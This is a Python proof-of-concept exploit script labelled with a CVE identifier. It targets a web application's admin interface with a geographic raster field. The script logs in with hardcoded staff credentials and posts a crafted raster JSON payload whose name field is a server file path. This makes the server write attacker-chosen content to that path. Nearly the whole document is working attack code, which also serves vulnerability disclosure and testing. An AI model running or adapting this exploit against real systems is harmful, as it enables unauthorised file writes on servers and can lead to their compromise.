#!/usr/bin/env python3
# CVE-2026-124827 - Joshua van der Poll
# https://github.com/joshuavanderpoll/CVE-2026-124827

import json
import sys

import requests

if len(sys.argv) < 2:
    print(f"Usage: {sys.argv[0]} <host>")
    sys.exit(1)

host = sys.argv[1].rstrip("/")
if not host.startswith("http"):
    host = f"http://{host}"

username = "staff"
password = "staffpass"
admin_path = "admin"
app_label = "poc"
model_name = "rasterdemo"
field_name = "raster"
target_path = "/tmp/pwned"
content = "CVE-2026-124827 file write proof"

session = requests.Session()

login_url = f"{host}/{admin_path}/login/"
resp = session.get(login_url)
csrf = session.cookies["csrftoken"]

session.post(login_url, data={
    "csrfmiddlewaretoken": csrf,
    "username": username,
    "password": password,
    "next": f"/{admin_path}/",
}, headers={"Referer": login_url})

add_url = f"{host}/{admin_path}/{app_label}/{model_name}/add/"
resp = session.get(add_url)
csrf = session.cookies["csrftoken"]

data_bytes = content.encode()
payload = json.dumps({
    "srid": 4326,
    "width": len(data_bytes),
    "height": 1,
    "driver": "EHdr",
    "name": target_path,
    "origin": [0, 0],
    "scale": [1, -1],
    "bands": [{"data": list(data_bytes), "size": [len(data_bytes), 1], "nodata_value": 0}],
})

resp = session.post(add_url, data={
    "csrfmiddlewaretoken": csrf,
    "name": "poc",
    field_name: payload,
}, headers={"Referer": add_url})

print(f"Status: {resp.status_code}")
print(f"File written to: {target_path}.bil")
